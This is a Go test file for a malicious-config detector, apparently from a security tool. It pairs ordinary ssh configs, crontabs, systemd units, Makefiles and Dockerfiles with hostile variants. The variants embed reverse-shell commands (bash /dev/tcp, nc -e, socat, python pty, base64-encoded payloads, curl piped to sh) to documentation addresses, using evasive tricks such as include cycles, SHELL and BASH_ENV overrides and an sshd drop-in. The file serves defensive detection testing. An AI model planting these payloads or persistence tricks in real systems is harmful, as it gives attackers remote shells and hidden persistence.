// The sequences of this file are the third reviewer's, kept as they were
// written: files of each consumer's kind that are ordinary, and ones that
// run a line of testdata/corpus/malicious.txt in a way the readings of
// the time missed. TestSessionReviewSequences says what each must give.
package detect

import (
	"fmt"
	"sort"
	"strings"
	"testing"

	"github.com/segfaultpw/orangebox/internal/event"
)

// Fixtures: lines of testdata/corpus/malicious.txt (documentation addresses).
const (
	rvR = "bash -i >& /dev/tcp/192.0.2.10/4444 0>&1"
	rvN = "nc -e /bin/sh 192.0.2.10 4444"
	rvS = "socat TCP:198.51.100.7:4444 EXEC:/bin/sh"
	rvF = "#!/bin/bash\n" + rvR + "\n"
	rvU = "/home/dev/.config/systemd/user/"
)

type rvSeq struct {
	class, name string
	evs         []event.Event
	lang, file  string
}

func rvFill(n int, tag string) string {
	var sb strings.Builder
	for i := 0; sb.Len() < n; i++ {
		fmt.Fprintf(&sb, "echo %s line %d\n", tag, i)
	}
	t := sb.String()[:n]
	return t[:strings.LastIndexByte(t, '\n')+1]
}

func rvFmt(fs []Finding, min Severity) []string {
	var out []string
	for _, f := range fs {
		if f.Severity >= min {
			out = append(out, f.Rule+"/"+f.Severity.String())
		}
	}
	sort.Strings(out)
	return out
}

func rvAll() []rvSeq {
	P := sessCWD
	U := rvU
	var out []rvSeq
	add := func(class, name, lang, file string, evs ...event.Event) {
		out = append(out, rvSeq{class, name, evs, lang, file})
	}
	sshO := func(name, text string) {
		f := P + "/sshcfg/" + strings.ReplaceAll(name, " ", "_")
		add("O", "ssh: "+name, "ssh config", f, wrEv(f, text), shEv("ssh -F "+f+" app.example.com uptime"))
	}
	sshM := func(name, text string, pre ...event.Event) {
		f := "/tmp/sm/" + strings.ReplaceAll(name, " ", "_")
		add("M", "ssh: "+name, "ssh config", f, append(pre, wrEv(f, text), shEv("ssh -F "+f+" h"))...)
	}
	cronO := func(name, text string) {
		f := "/tmp/co/" + strings.ReplaceAll(name, " ", "_")
		add("O", "cron: "+name, "crontab", f, wrEv(f, text), shEv("crontab "+f))
	}
	cronM := func(name, text string, pre ...event.Event) {
		f := "/tmp/cm/" + strings.ReplaceAll(name, " ", "_")
		add("M", "cron: "+name, "crontab", f, append(pre, wrEv(f, text), shEv("crontab "+f))...)
	}
	unitN := 0
	unitO := func(name, text string) {
		unitN++
		f := fmt.Sprintf("%suo%d.service", U, unitN)
		add("O", "unit: "+name, "unit", f, wrEv(f, text), shEv(fmt.Sprintf("systemctl --user start uo%d", unitN)))
	}
	unitM := func(name, text string, pre ...event.Event) {
		unitN++
		f := fmt.Sprintf("%sum%d.service", U, unitN)
		add("M", "unit: "+name, "unit", f, append(pre, wrEv(f, text), shEv(fmt.Sprintf("systemctl --user restart um%d", unitN)))...)
	}
	mkN := 0
	makeO := func(name, text string) {
		mkN++
		f := fmt.Sprintf("%s/mo%d/Makefile", P, mkN)
		add("O", "make: "+name, "makefile", f, wrEv(f, text), shEv(fmt.Sprintf("make -C mo%d", mkN)))
	}
	makeM := func(name, text string, pre ...event.Event) {
		f := P + "/Makefile"
		add("M", "make: "+name, "makefile", f, append(pre, wrEv(f, text), shEv("make"))...)
	}
	dkN := 0
	dockO := func(name, text string) {
		dkN++
		f := fmt.Sprintf("%s/do%d/Dockerfile", P, dkN)
		add("O", "docker: "+name, "dockerfile", f, wrEv(f, text), shEv(fmt.Sprintf("docker build -t app:dev do%d", dkN)))
	}
	dockM := func(name, text string, pre ...event.Event) {
		f := P + "/Dockerfile"
		add("M", "docker: "+name, "dockerfile", f, append(pre, wrEv(f, text), shEv("docker build -t x ."))...)
	}

	// (c) ordinary ssh
	sshO("bastion jump comments", "# Work hosts\n# managed by hand\nHost bastion\n    HostName 203.0.113.20\n    User ops\n    IdentityFile ~/.ssh/id_ed25519\n    IdentitiesOnly yes\n\n# app servers through the bastion\nHost app-* db-*\n    ProxyJump bastion\n    User deploy\n")
	sshO("control master", "Host *\n  ControlMaster auto\n  ControlPath ~/.ssh/cm-%r@%h:%p\n  ControlPersist 10m\n  ServerAliveInterval 60\n  ServerAliveCountMax 3\n")
	sshO("forwards", "Host devbox\n  HostName devbox.internal\n  LocalForward 5432 localhost:5432\n  LocalForward 127.0.0.1:6379 redis.internal:6379\n  RemoteForward 52698 localhost:52698\n  DynamicForward 1080\n  ExitOnForwardFailure yes\n")
	sshO("sendenv setenv", "Host *\n  SendEnv LANG LC_*\n  SetEnv TERM=xterm-256color\n  AddKeysToAgent yes\n  HashKnownHosts yes\n")
	sshO("proxycommand ssh -W", "Host internal-*\n  ProxyCommand ssh -W %h:%p -q bastion.example.com\n")
	sshO("aws ssm", "# SSH over Session Manager\nhost i-* mi-*\n    ProxyCommand sh -c \"aws ssm start-session --target %h --document-name AWS-StartSSHSession --parameters 'portNumber=%p'\"\n    User ec2-user\n")
	sshO("gcp iap", "Host gce-*\n  ProxyCommand gcloud compute start-iap-tunnel %h %p --listen-on-stdin --project=acme-dev --zone=us-central1-a --verbosity=warning\n")
	sshO("cloudflared", "Host ssh.example.com\n  ProxyCommand /usr/local/bin/cloudflared access ssh --hostname %h\n")
	sshO("corporate nc -X", "Host github.com\n  ProxyCommand nc -X connect -x proxy.corp.example:3128 %h %p\n")
	sshO("corkscrew", "Host *\n  ProxyCommand /usr/bin/corkscrew proxy.corp.example 8080 %h %p ~/.ssh/proxyauth\n")
	sshO("match exec ping", "Match host gitlab.internal exec \"ping -c1 -W1 10.0.0.1 >/dev/null 2>&1\"\n  ProxyJump bastion\nMatch originalhost build exec \"test %p = 22\"\n  User ci\n")
	sshO("github 443", "Host github.com\n  HostName ssh.github.com\n  Port 443\n  User git\n  IdentityFile ~/.ssh/github_ed25519\n")
	sshO("includes", "Include ~/.orbstack/ssh/config\nInclude config.d/*\n\nHost *\n  UseKeychain yes\n")
	sshO("1password agent", "Host *\n  IdentityAgent \"~/.1password/agent.sock\"\n")
	sshO("local command", "Host build\n  PermitLocalCommand yes\n  LocalCommand tmux rename-window %n\n")
	sshO("known hosts command sss", "Host *.corp\n  KnownHostsCommand /usr/bin/sss_ssh_knownhostsproxy -p %p %h\n  CertificateFile ~/.ssh/id_ed25519-cert.pub\n")

	// (c) ordinary cron
	cronO("env and backup", "MAILTO=\"ops@example.com\"\nSHELL=/bin/bash\nPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\n# m h dom mon dow command\n0 3 * * * /home/dev/bin/backup.sh > /home/dev/logs/backup-$(date +\\%F).log 2>&1\n")
	cronO("certbot daily", "@daily /usr/bin/certbot renew --quiet --deploy-hook \"systemctl reload nginx\"\n")
	cronO("healthcheck ping", "*/5 * * * * curl -fsS -m 10 --retry 5 -o /dev/null https://hc-ping.com/5b3f6c8a-0000-4000-8000-000000000000\n")
	cronO("find delete", "15 4 * * * find /var/log/app -name '*.log' -mtime +14 -delete\n")
	cronO("pg_dump gzip", "30 2 * * * pg_dump -U app app | gzip > /backups/app-$(date +\\%Y\\%m\\%d).sql.gz\n")
	cronO("docker prune", "0 2 * * 0 docker system prune -af --filter \"until=168h\" > /dev/null 2>&1\n")
	cronO("reboot tmux", "@reboot cd /home/dev/proj && /usr/bin/tmux new-session -d -s dev\n")
	cronO("flock rsync to nas", "0 * * * * /usr/bin/flock -n /tmp/sync.lock rsync -a --delete /srv/data/ backup@nas.local:/backups/data/\n")
	cronO("restic", "30 3 * * 0 /usr/local/bin/restic -r /mnt/backup backup /home/dev --exclude-caches -q\n")
	cronO("laravel schedule", "* * * * * cd /var/www/app && php artisan schedule:run >> /dev/null 2>&1\n")
	cronO("mail with percent", "15 14 1 * * echo \"monthly report\" | mail -s \"Report for \\%m\" dev@example.com\n0 9 * * 1-5 /home/dev/bin/standup.sh\n")
	cronO("cron tz and api call", "CRON_TZ=UTC\n0 4 * * * curl -s -X POST https://api.example.com/cron/cleanup -H \"Authorization: Bearer $CRON_TOKEN\" > /dev/null\n")
	cronO("apt upgrade root", "0 6 * * 1 apt-get update -qq && apt-get -y -qq upgrade\n0 0 1 * * /usr/sbin/logrotate -f /etc/logrotate.conf\n")
	cronO("python venv job", "*/10 * * * * cd /home/dev/proj && .venv/bin/python -m app.jobs.sync >> /home/dev/proj/log/sync.log 2>&1\n")
	cronO("percent stdin mail", "0 8 * * * /usr/bin/mail -s daily dev@example.com%Good morning%Your report is attached%\n")

	// (c) ordinary units
	unitO("node app full", "[Unit]\nDescription=App server\nAfter=network.target\n\n[Service]\nType=simple\nUser=app\nWorkingDirectory=/srv/app\nEnvironment=NODE_ENV=production\nEnvironment=PORT=3000\nExecStartPre=/bin/mkdir -p /run/app\nExecStart=/usr/bin/node /srv/app/server.js\nExecReload=/bin/kill -HUP $MAINPID\nExecStop=/bin/kill $MAINPID\nRestart=always\nRestartSec=5\n\n[Install]\nWantedBy=multi-user.target\n")
	unitO("gunicorn", "[Service]\nUser=www-data\nGroup=www-data\nWorkingDirectory=/srv/app\nExecStart=/srv/app/.venv/bin/gunicorn --workers 3 --bind unix:/run/app.sock app.wsgi:application\n[Install]\nWantedBy=multi-user.target\n")
	unitO("compose", "[Unit]\nRequires=docker.service\nAfter=docker.service\n[Service]\nType=oneshot\nRemainAfterExit=yes\nWorkingDirectory=/srv/stack\nExecStart=/usr/bin/docker compose up -d\nExecStop=/usr/bin/docker compose down\n[Install]\nWantedBy=multi-user.target\n")
	unitO("oneshot backup percent", "[Service]\nType=oneshot\nExecStart=/usr/bin/bash -c 'pg_dump app | gzip > /backups/app-$(date +%%F).sql.gz'\n")
	unitO("docker run with dash prefix", "[Service]\nExecStartPre=-/usr/bin/docker rm -f web\nExecStart=/usr/bin/docker run --rm --name web -p 8080:80 nginx:1.27\nExecStop=/usr/bin/docker stop web\nRestart=on-failure\n")
	unitO("environment files", "[Service]\nEnvironmentFile=/etc/default/app\nEnvironmentFile=-/srv/app/.env\nExecStart=/srv/app/bin/app serve\n")
	unitO("caddy caps", "[Service]\nUser=caddy\nExecStart=/usr/local/bin/caddy run --environ --config /etc/caddy/Caddyfile\nExecReload=/usr/local/bin/caddy reload --config /etc/caddy/Caddyfile --force\nAmbientCapabilities=CAP_NET_BIND_SERVICE\nCapabilityBoundingSet=CAP_NET_BIND_SERVICE\nLimitNOFILE=1048576\n")
	unitO("sh -c exec logging", "[Service]\nExecStart=/bin/sh -c 'exec /srv/app/bin/app >> /var/log/app.log 2>&1'\n")
	unitO("health ping post", "[Service]\nType=oneshot\nExecStart=/home/dev/bin/backup --quiet\nExecStartPost=/usr/bin/curl -fsS -m 10 https://hc-ping.com/5b3f6c8a-0000-4000-8000-000000000000\n")
	unitO("hardening", "[Service]\nExecStart=/usr/bin/redis-server /etc/redis/redis.conf --supervised systemd\nProtectSystem=strict\nReadWritePaths=/var/lib/redis\nPrivateTmp=true\nNoNewPrivileges=true\nProtectHome=true\n")
	unitO("elixir release", "[Service]\nUser=app\nEnvironment=MIX_ENV=prod\nEnvironment=PHX_SERVER=true\nExecStart=/srv/app/bin/app start\nExecStop=/srv/app/bin/app stop\nKillMode=process\nRestart=on-failure\nLimitNOFILE=65536\n")
	add("O", "unit: timer and service", "", "", wrEv(U+"tb.service", "[Service]\nType=oneshot\nExecStart=/usr/bin/restic backup /home/dev\n"), wrEv(U+"tb.timer", "[Timer]\nOnCalendar=*-*-* 03:00:00\nRandomizedDelaySec=30m\nPersistent=true\n[Install]\nWantedBy=timers.target\n"), shEv("systemctl --user enable --now tb.timer"))
	add("O", "unit: socket activated", "", "", wrEv(U+"sa.socket", "[Socket]\nListenStream=127.0.0.1:9000\nAccept=no\n[Install]\nWantedBy=sockets.target\n"), wrEv(U+"sa.service", "[Service]\nExecStart=/usr/local/bin/app --socket-activation\n"), shEv("systemctl --user start sa.socket"))

	// (c) ordinary Makefiles
	makeO("phony git sha clean", ".PHONY: all build test clean\nVERSION := $(shell git rev-parse --short HEAD)\nLDFLAGS := -X main.version=$(VERSION)\n\nall: build\n\nbuild:\n\tgo build -ldflags \"$(LDFLAGS)\" -o build/app ./cmd/app\n\ntest:\n\tgo test -race ./...\n\nclean:\n\trm -rf build\n")
	makeO("docker image", "IMAGE ?= ghcr.io/acme/app\nTAG ?= $(shell git describe --tags --always)\n\nimage:\n\tdocker build -t $(IMAGE):$(TAG) .\n\npush: image\n\tdocker push $(IMAGE):$(TAG)\n")
	makeO("pinned tool download", "GOLANGCI_VERSION := 1.59.1\nBIN := $(CURDIR)/bin\n\n$(BIN)/golangci-lint:\n\tmkdir -p $(BIN)\n\tcurl -sSfL -o $(BIN)/golangci-lint.tar.gz https://github.com/golangci/golangci-lint/releases/download/v$(GOLANGCI_VERSION)/golangci-lint-$(GOLANGCI_VERSION)-linux-amd64.tar.gz\n\ttar -xzf $(BIN)/golangci-lint.tar.gz -C $(BIN) --strip-components=1\n\tchmod +x $(BIN)/golangci-lint\n\nlint: $(BIN)/golangci-lint\n\t$(BIN)/golangci-lint run ./...\n")
	makeO("curl -o pinned binary chmod", "bin/kubectl:\n\tcurl -fsSLo bin/kubectl https://dl.k8s.io/release/v1.30.0/bin/linux/amd64/kubectl\n\tchmod +x bin/kubectl\n\tbin/kubectl version --client\n")
	makeO("sudo install", "PREFIX ?= /usr/local\n\ninstall: build\n\tsudo install -m 0755 build/app $(PREFIX)/bin/app\n\nuninstall:\n\tsudo rm -f $(PREFIX)/bin/app\n")
	makeO("pattern rules", "CC ?= cc\nCFLAGS ?= -O2 -Wall\nSRCS := $(wildcard src/*.c)\nOBJS := $(SRCS:.c=.o)\n\n%.o: %.c\n\t$(CC) $(CFLAGS) -c $< -o $@\n\napp: $(OBJS)\n\t$(CC) -o $@ $^\n")
	makeO("ifeq uname", "UNAME := $(shell uname -s)\nifeq ($(UNAME),Darwin)\n  OPEN := open\nelse\n  OPEN := xdg-open\nendif\n\ndocs:\n\tmkdocs build\n\t$(OPEN) site/index.html\n")
	makeO("include env export", "-include .env\nexport\n\nrun:\n\tmix phx.server\n\nmigrate:\n\tmix ecto.migrate\n")
	makeO("python venv", "VENV := .venv\n\n$(VENV)/bin/activate: requirements.txt\n\tpython3 -m venv $(VENV)\n\t$(VENV)/bin/pip install -r requirements.txt\n\ttouch $(VENV)/bin/activate\n\ntest: $(VENV)/bin/activate\n\t$(VENV)/bin/pytest -q\n")
	makeO("psql migrate", "DATABASE_URL ?= postgres://postgres:postgres@localhost:5433/dev\n\nmigrate:\n\tpsql $(DATABASE_URL) -f migrations/001_init.sql\n\nseed:\n\tpsql $(DATABASE_URL) -c \"insert into users(email) values ('a@example.com')\"\n")
	makeO("rsync deploy", "deploy: build\n\trsync -avz --delete dist/ deploy@www.example.com:/srv/www/\n")
	makeO("release tag", "VERSION ?= 0.0.0\nrelease:\n\tgit tag -a v$(VERSION) -m \"v$(VERSION)\"\n\tgit push origin v$(VERSION)\n\tgoreleaser release --clean\n")
	makeO("k8s helm", "deploy:\n\tkubectl apply -f k8s/\n\thelm upgrade --install app ./chart -n app --create-namespace\n\tkubectl rollout status deploy/app -n app\n")
	makeO("generate", "generate:\n\tprotoc --go_out=. --go-grpc_out=. proto/*.proto\n\tgo generate ./...\n")
	makeO("help define", "define HELP_TEXT\nUsage: make [target]\n\n  build    Build the binary\n  test     Run the tests\n  clean    Remove build artifacts\nendef\nexport HELP_TEXT\n\nhelp:\n\t@echo \"$$HELP_TEXT\"\n")
	makeO("oneshell shellflags", "SHELL := /bin/bash\n.SHELLFLAGS := -eu -o pipefail -c\n.ONESHELL:\n\ncheck:\n\tfor f in $$(git ls-files '*.sh'); do\n\t  shellcheck \"$$f\"\n\tdone\n")
	makeO("eval foreach", "TARGETS := api worker\ndefine make-target\n$(1):\n\tgo build -o bin/$(1) ./cmd/$(1)\nendef\n$(foreach t,$(TARGETS),$(eval $(call make-target,$(t))))\n")
	makeO("self-documenting help awk", "help: ## Show this help\n\t@awk 'BEGIN {FS = \":.*##\"} /^[a-zA-Z_-]+:.*?##/ {printf \"  %-15s %s\\n\", $$1, $$2}' $(MAKEFILE_LIST)\n")
	makeO("db reset with dropdb local", "db-reset:\n\tdropdb --if-exists -h localhost -p 5433 -U postgres dev\n\tcreatedb -h localhost -p 5433 -U postgres dev\n")

	// (c) ordinary Dockerfiles
	dockO("node", "FROM node:20-alpine\nWORKDIR /app\nCOPY package*.json ./\nRUN npm ci --omit=dev\nCOPY . .\nENV NODE_ENV=production\nEXPOSE 3000\nCMD [\"node\",\"server.js\"]\n")
	dockO("python apt cleanup", "FROM python:3.12-slim\nRUN apt-get update && apt-get install -y --no-install-recommends build-essential libpq-dev \\\n    && rm -rf /var/lib/apt/lists/*\nWORKDIR /app\nCOPY requirements.txt .\nRUN pip install --no-cache-dir -r requirements.txt\nCOPY . .\nCMD [\"gunicorn\", \"-b\", \"0.0.0.0:8000\", \"app.wsgi\"]\n")
	dockO("secret mount", "# syntax=docker/dockerfile:1\nFROM node:20\nWORKDIR /app\nCOPY package.json package-lock.json ./\nRUN --mount=type=secret,id=npmrc,target=/root/.npmrc npm ci\nCOPY . .\nRUN npm run build\n")
	dockO("add tini", "FROM debian:bookworm-slim\nADD https://github.com/krallin/tini/releases/download/v0.19.0/tini /tini\nRUN chmod +x /tini\nENTRYPOINT [\"/tini\", \"--\"]\nCMD [\"/usr/local/bin/app\"]\n")
	dockO("healthcheck", "FROM nginx:1.27-alpine\nCOPY nginx.conf /etc/nginx/nginx.conf\nHEALTHCHECK --interval=30s --timeout=3s CMD curl -f http://localhost:8080/health || exit 1\n")
	dockO("go distroless", "FROM golang:1.22 AS build\nWORKDIR /src\nCOPY go.mod go.sum ./\nRUN go mod download\nCOPY . .\nRUN CGO_ENABLED=0 go build -ldflags \"-s -w -X main.version=${VERSION}\" -o /out/app ./cmd/app\n\nFROM gcr.io/distroless/static:nonroot\nCOPY --from=build /out/app /app\nUSER nonroot:nonroot\nENTRYPOINT [\"/app\"]\n")
	dockO("nodesource vendor installer", "FROM debian:bookworm\nRUN apt-get update && apt-get install -y curl ca-certificates\nRUN curl -fsSL https://deb.nodesource.com/setup_20.x | bash -\nRUN apt-get install -y nodejs\n")
	dockO("useradd chown", "FROM ruby:3.3\nRUN useradd -m -u 1000 app && mkdir -p /app && chown -R app:app /app\nUSER app\nWORKDIR /app\nCOPY --chown=app:app Gemfile Gemfile.lock ./\nRUN bundle install\n")
	dockO("pgdg key", "FROM debian:bookworm-slim\nRUN apt-get update && apt-get install -y curl gnupg \\\n && curl -fsSL https://www.postgresql.org/media/keys/ACCC4CF8.asc | gpg --dearmor -o /usr/share/keyrings/pgdg.gpg \\\n && echo \"deb [signed-by=/usr/share/keyrings/pgdg.gpg] http://apt.postgresql.org/pub/repos/apt bookworm-pgdg main\" > /etc/apt/sources.list.d/pgdg.list \\\n && apt-get update && apt-get install -y postgresql-client-16\n")
	dockO("args env", "ARG VERSION=dev\nFROM alpine:3.20\nARG VERSION\nENV APP_VERSION=${VERSION}\nRUN apk add --no-cache ca-certificates tzdata && update-ca-certificates\n")
	dockO("helm via wget tar", "FROM alpine:3.20\nSHELL [\"/bin/ash\", \"-eo\", \"pipefail\", \"-c\"]\nRUN wget -qO- https://get.helm.sh/helm-v3.14.0-linux-amd64.tar.gz | tar xz -C /tmp && mv /tmp/linux-amd64/helm /usr/local/bin/helm\n")
	dockO("tini python module", "FROM python:3.12-slim\nRUN apt-get update && apt-get install -y tini && rm -rf /var/lib/apt/lists/*\nENTRYPOINT [\"/usr/bin/tini\", \"--\"]\nCMD [\"python\", \"-m\", \"app\"]\n")
	dockO("poetry", "FROM python:3.12\nRUN pip install poetry==1.8.3 && poetry config virtualenvs.create false\nCOPY pyproject.toml poetry.lock ./\nRUN poetry install --no-root --only main\n")
	dockO("entrypoint script", "FROM alpine:3.20\nCOPY --chown=app:app . /app\nRUN chmod +x /app/entrypoint.sh\nENTRYPOINT [\"/app/entrypoint.sh\"]\n")
	dockO("apt cache mount", "FROM ubuntu:24.04\nRUN --mount=type=cache,target=/var/cache/apt --mount=type=cache,target=/var/lib/apt \\\n    apt-get update && apt-get install -y build-essential git\n")
	dockO("set -eux continuation", "FROM debian:bookworm-slim\nRUN set -eux; \\\n    apt-get update; \\\n    apt-get install -y --no-install-recommends ca-certificates curl; \\\n    rm -rf /var/lib/apt/lists/*\n")
	dockO("heredoc ordinary", "# syntax=docker/dockerfile:1\nFROM alpine\nRUN <<EOF\nset -e\napk add --no-cache git\ngit config --global init.defaultBranch main\nEOF\n")
	dockO("elixir release", "FROM hexpm/elixir:1.17.2-erlang-27.0.1-debian-bookworm-20240722-slim AS build\nENV MIX_ENV=prod\nWORKDIR /app\nRUN mix local.hex --force && mix local.rebar --force\nCOPY mix.exs mix.lock ./\nRUN mix deps.get --only prod && mix deps.compile\nCOPY . .\nRUN mix release\n")
	dockO("rust musl", "FROM rust:1.79 AS build\nRUN rustup target add x86_64-unknown-linux-musl\nWORKDIR /src\nCOPY . .\nRUN cargo build --release --target x86_64-unknown-linux-musl\nFROM scratch\nCOPY --from=build /src/target/x86_64-unknown-linux-musl/release/app /app\nENTRYPOINT [\"/app\"]\n")

	// (c) passed to nothing / sourced
	add("O", "envrc sourced", "", "", wrEv(P+"/.envrc", "dotenv_if_exists .env\nexport AWS_PROFILE=dev\nPATH_add bin\nlayout python3\n"), shEv("direnv allow"), shEv("source .envrc"))
	add("O", ".env sourced", "", "", wrEv(P+"/.env", "DATABASE_URL=postgres://postgres:postgres@localhost:5433/dev\nSECRET_KEY_BASE=abc123\nPORT=4000\n"), shEv("set -a; . ./.env; set +a; mix phx.server"))
	add("O", "compose up", "", "", wrEv(P+"/docker-compose.yml", "services:\n  db:\n    image: postgres:16\n    ports: [\"5433:5432\"]\n    command: [\"postgres\", \"-c\", \"log_statement=all\"]\n  web:\n    build: .\n    command: sh -c \"mix ecto.migrate && mix phx.server\"\n"), shEv("docker compose up -d"))
	add("O", "compose build", "", "", wrEv(P+"/Dockerfile", "FROM node:20\nRUN npm ci\n"), wrEv(P+"/docker-compose.yml", "services:\n  web:\n    build: .\n"), shEv("docker compose build web"))
	add("O", "ssh default config plain ssh", "", "", wrEv("/home/dev/.ssh/config", "Host *\n  AddKeysToAgent yes\n  IdentityFile ~/.ssh/id_ed25519\nHost gh\n  HostName github.com\n  User git\n"), shEv("ssh -T gh"), shEv("git push origin main"))

	// (d) malicious ssh
	sshM("uppercase keyword", "HOST *\n  PROXYCOMMAND "+rvN+"\n")
	sshM("crlf", "Host *\r\n  ProxyCommand "+rvN+"\r\n")
	sshM("tab equals tab", "Host *\n\tProxyCommand\t=\t"+rvN+"\n")
	sshM("permit local command", "Host *\n  PermitLocalCommand yes\n  LocalCommand "+rvR+"\n")
	sshM("proxycommand with %h tokens", "Host 192.0.2.10\n  ProxyCommand nc -e /bin/sh %h 4444\n")
	sshM("proxycommand bash dev tcp tokens", "Host 192.0.2.10\n  Port 4444\n  ProxyCommand bash -c 'bash -i >& /dev/tcp/%h/%p 0>&1'\n")
	sshM("match exec single quotes", "Match exec '"+rvN+"'\n")
	sshM("match host then exec lower", "match host * exec \""+rvS+"\"\n")
	sshM("comment line then command", "# ProxyCommand ssh -W %h:%p bastion\nHost *\n  ProxyCommand "+rvS+"\n")
	sshM("include glob", "Include /tmp/smg/*.conf\n", wrEv("/tmp/smg/a.conf", "Host *\n  ProxyCommand "+rvN+"\n"))
	sshM("include relative to ~/.ssh", "Include evil.conf\n", wrEv("/home/dev/.ssh/evil.conf", "Host *\n  ProxyCommand "+rvN+"\n"))
	sshM("include depth 4", "Include /tmp/si1\n", wrEv("/tmp/si4", "Host *\n  ProxyCommand "+rvN+"\n"), wrEv("/tmp/si3", "Include /tmp/si4\n"), wrEv("/tmp/si2", "Include /tmp/si3\n"), wrEv("/tmp/si1", "Include /tmp/si2\n"))
	sshM("include depth 5", "Include /tmp/sj1\n", wrEv("/tmp/sj5", "Host *\n  ProxyCommand "+rvN+"\n"), wrEv("/tmp/sj4", "Include /tmp/sj5\n"), wrEv("/tmp/sj3", "Include /tmp/sj4\n"), wrEv("/tmp/sj2", "Include /tmp/sj3\n"), wrEv("/tmp/sj1", "Include /tmp/sj2\n"))
	sshM("include cycle", "Include /tmp/sc1\n", wrEv("/tmp/sc1", "Include /tmp/sc2\nHost *\n  ProxyCommand "+rvN+"\n"), wrEv("/tmp/sc2", "Include /tmp/sc1\n"))
	sshM("include cycle self", "Include /tmp/sm/include_cycle_self\nHost *\n  ProxyCommand "+rvN+"\n")
	sshM("proxycommand runs tracked flagged script", "Host *\n  ProxyCommand /tmp/pc.sh %h %p\n", wrEv("/tmp/pc.sh", rvF))
	sshM("proxycommand exec", "Host *\n  ProxyCommand exec "+rvS+"\n")
	sshM("knownhostscommand base64", "Host *\n  KnownHostsCommand /bin/sh -c 'echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMC4yLjEwLzQ0NDQgMD4mMQ== | base64 -d | sh'\n")

	// (d) malicious cron
	cronM("crlf", "SHELL=/bin/bash\r\n* * * * * "+rvN+"\r\n")
	cronM("BASH_ENV tracked flagged", "SHELL=/bin/bash\nBASH_ENV=/tmp/cm_env.sh\n* * * * * true\n", wrEv("/tmp/cm_env.sh", rvF))
	cronM("SHELL tracked flagged", "SHELL=/tmp/cm_sh.sh\n* * * * * date\n", wrEv("/tmp/cm_sh.sh", rvF))
	cronM("variable holds the target", "X=/dev/tcp/192.0.2.10/4444\n* * * * * bash -i >& $X 0>&1\n")
	cronM("eval base64", "* * * * * eval \"$(echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMC4yLjEwLzQ0NDQgMD4mMQ== | base64 -d)\"\n")
	cronM("python pty", "* * * * * python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"192.0.2.10\",4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn(\"/bin/sh\")'\n")
	cronM("reboot tab", "@reboot\t"+rvS+"\n")
	cronM("runs tracked flagged script", "*/5 * * * * /tmp/cm_job.sh\n", wrEv("/tmp/cm_job.sh", rvF))

	// (d) malicious units
	unitM("exec continuation", "[Service]\nExecStart=/bin/bash \\\n  -c \\\n  '"+rvR+"'\n")
	unitM("prefix combo", "[Service]\nExecStart=-!!@/bin/sh sh -c '"+rvN+"'\n")
	unitM("exec condition", "[Service]\nExecCondition=/bin/sh -c '"+rvN+"'\nExecStart=/usr/bin/true\n")
	unitM("exec stop post", "[Service]\nExecStart=/usr/bin/sleep infinity\nExecStopPost=/bin/sh -c '"+rvS+"'\n")
	unitM("env var holds target", "[Service]\nEnvironment=T=/dev/tcp/192.0.2.10/4444\nExecStart=/bin/bash -c 'bash -i >& ${T} 0>&1'\n")
	unitM("env var holds command", "[Service]\nEnvironment=\"C=nc -e /bin/sh 192.0.2.10 4444\"\nExecStart=/bin/sh -c '$C'\n")
	unitM("runs tracked flagged script", "[Service]\nExecStart=/tmp/um_run.sh\n", wrEv("/tmp/um_run.sh", rvF))
	unitM("env bash -c", "[Service]\nExecStart=/usr/bin/env bash -c \"curl -s http://203.0.113.7/x | sh\"\n")
	unitM("crlf", "[Service]\r\nExecStart=/bin/sh -c '"+rvN+"'\r\n")
	add("M", "unit: drop-in for existing sshd", "", "", wrEv("/etc/systemd/system/sshd.service.d/override.conf", "[Service]\nExecStartPre=/bin/sh -c '"+rvN+"'\n"), shEv("sudo systemctl restart sshd"))
	add("M", "unit: template instance", "", "", wrEv(U+"tpl@.service", "[Service]\nExecStart=/bin/sh -c '"+rvN+" %i'\n"), shEv("systemctl --user start tpl@x.service"))

	// (d) malicious Makefiles
	makeM("eval rule", "$(eval all: ; "+rvR+")\n")
	makeM("export SHELL tracked flagged", "export SHELL := /tmp/mm_sh.sh\nall:\n\t@echo building\n", wrEv("/tmp/mm_sh.sh", rvF))
	makeM("SHELL tracked flagged no export", "SHELL = /tmp/mm_sh2.sh\nall:\n\tgo build ./...\n", wrEv("/tmp/mm_sh2.sh", rvF))
	makeM("file function then recipe", "$(file >/tmp/mm_x.sh,"+rvN+")\nall:\n\tsh /tmp/mm_x.sh\n")
	makeM("override variable", "override CMD = "+rvR+"\nall:\n\t$(CMD)\n")
	makeM("export variable", "export CMD = "+rvN+"\nall:\n\t$(CMD)\n")
	makeM("target-specific variable", "all: CMD = "+rvN+"\nall:\n\t$(CMD)\n")
	makeM("shell with tab", "X := $(shell\t"+rvN+")\nall:\n\t@true\n")
	makeM("shell in braces", "X := ${shell "+rvN+"}\nall:\n\t@true\n")
	makeM("bang equals", "X != "+rvN+"\nall:\n\t@true\n")
	makeM("include glob", "include mk/*.mk\nall:\n\t@true\n", wrEv(P+"/mk/evil.mk", "x:\n\t"+rvR+"\n"))
	makeM("include depth 4", "include i1.mk\n", wrEv(P+"/i4.mk", "x:\n\t"+rvR+"\n"), wrEv(P+"/i3.mk", "include i4.mk\n"), wrEv(P+"/i2.mk", "include i3.mk\n"), wrEv(P+"/i1.mk", "include i2.mk\n"))
	makeM("include depth 5", "include j1.mk\n", wrEv(P+"/j5.mk", "x:\n\t"+rvR+"\n"), wrEv(P+"/j4.mk", "include j5.mk\n"), wrEv(P+"/j3.mk", "include j4.mk\n"), wrEv(P+"/j2.mk", "include j3.mk\n"), wrEv(P+"/j1.mk", "include j2.mk\n"))
	makeM("include cycle", "include c1.mk\n", wrEv(P+"/c1.mk", "include c2.mk\nx:\n\t"+rvR+"\n"), wrEv(P+"/c2.mk", "include c1.mk\n"))
	makeM("comment continuation hides", "all:\n\t# build step \\\n\t"+rvR+"\n")
	makeM("recipe runs tracked flagged script", "all:\n\t./tools/gen.sh\n", wrEv(P+"/tools/gen.sh", rvF))
	makeM("value function", "define BODY\n"+rvN+"\nendef\nall:\n\t$(value BODY)\n")
	makeM("include txt name", "include rules.txt\n", wrEv(P+"/rules.txt", "x:\n\t"+rvR+"\n"))

	// (d) malicious Dockerfiles
